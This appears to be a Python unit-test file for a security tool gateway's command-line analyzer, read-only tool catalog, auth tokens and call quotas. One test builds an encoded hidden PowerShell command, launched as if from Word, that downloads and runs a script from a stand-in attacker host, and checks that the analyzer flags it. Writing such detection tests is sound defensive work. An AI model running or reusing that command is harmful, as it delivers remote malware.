import base64
import unittest
from unittest.mock import patch

from fastapi.testclient import TestClient

import app as gw
from cmd_analyzer import analyze_commandline


class ToolGatewayTests(unittest.TestCase):
    def setUp(self):
        self.client = TestClient(gw.app)
        gw.CASE_CALL_COUNTS.clear()
        gw.AUDIT_LOG.clear()

    def test_cmd_analyzer_decodes_utf16le_base64_and_extracts_iocs(self):
        script = "IEX (New-Object Net.WebClient).DownloadString('https://evil.invalid/payload.ps1')"
        encoded = base64.b64encode(script.encode("utf-16le")).decode("ascii")
        result = analyze_commandline(
            command_line=f"powershell.exe -NoP -W Hidden -Enc {encoded}",
            process_name=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent_process=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        )
        self.assertEqual(result["severity"], "HIGH")
        self.assertGreaterEqual(result["risk_score"], 80)
        self.assertEqual(result["commands_executed"], [])
        self.assertIn("IEX", result["decoded_strings"][0]["decoded"])
        self.assertIn("https://evil.invalid/payload.ps1", result["extracted_iocs"]["urls"])
        self.assertIn("evil.invalid", result["extracted_iocs"]["domains"])
        self.assertIn("powershell.exe", result["lolbins"])

    def test_tool_catalog_contains_only_read_tools(self):
        res = self.client.get("/tools")
        self.assertEqual(res.status_code, 200)
        tools = res.json()["tools"]
        self.assertTrue(all(t["lane"] == "read" for t in tools))
        names = {t["name"] for t in tools}
        self.assertIn("cmd.analyze_commandline", names)
        self.assertIn("siem.get_process_tree", names)
        self.assertIn("siem.get_process_prevalence", names)
        self.assertNotIn("writeback.splunk.tune", names)

    def test_unknown_tool_is_rejected_with_403(self):
        res = self.client.post("/tools/siem.run_raw_spl/invoke", json={"case_id": "C-1", "arguments": {}})
        self.assertEqual(res.status_code, 403)

    def test_dual_lane_auth_and_quota(self):
        with patch.object(gw, "TOOL_GATEWAY_READ_TOKEN", "read-secret"), \
             patch.object(gw, "TOOL_GATEWAY_WRITE_TOKEN", "write-secret"), \
             patch.object(gw, "MAX_TOOL_CALLS_PER_CASE", 2):
            self.assertEqual(self.client.get("/tools").status_code, 401)
            self.assertEqual(self.client.get("/tools", headers={"Authorization": "Bearer write-secret"}).status_code, 401)
            self.assertEqual(self.client.get("/tools", headers={"Authorization": "Bearer read-secret"}).status_code, 200)

            # Read token cannot invoke writeback
            wb = self.client.post(
                "/writeback/splunk/tune",
                headers={"Authorization": "Bearer read-secret"},
                json={"rule_name": "R", "decision": "approved_all"},
            )
            self.assertEqual(wb.status_code, 401)

            # Per-case quota
            h = {"Authorization": "Bearer read-secret"}
            r1 = self.client.post("/tools/cmd.analyze_commandline/invoke", headers=h, json={"case_id": "C-Q", "arguments": {"command_line": "whoami"}})
            r2 = self.client.post("/tools/cmd.analyze_commandline/invoke", headers=h, json={"case_id": "C-Q", "arguments": {"command_line": "whoami"}})
            r3 = self.client.post("/tools/cmd.analyze_commandline/invoke", headers=h, json={"case_id": "C-Q", "arguments": {"command_line": "whoami"}})
            self.assertEqual(r1.status_code, 200)
            self.assertEqual(r2.status_code, 200)
            self.assertEqual(r3.status_code, 429)

    def test_gateway_console_and_overview(self):
        html = self.client.get("/")
        self.assertEqual(html.status_code, 200)
        self.assertIn("Tool Vault Gateway", html.text)
        self.assertIn('id="tab-siem"', html.text)
        self.assertIn('id="tab-phish"', html.text)
        self.assertIn('id="tab-cmd"', html.text)
        ov = self.client.get("/api/overview")
        self.assertEqual(ov.status_code, 200)
        self.assertEqual(len(ov.json()["tools"]), 7)


if __name__ == "__main__":
    unittest.main()
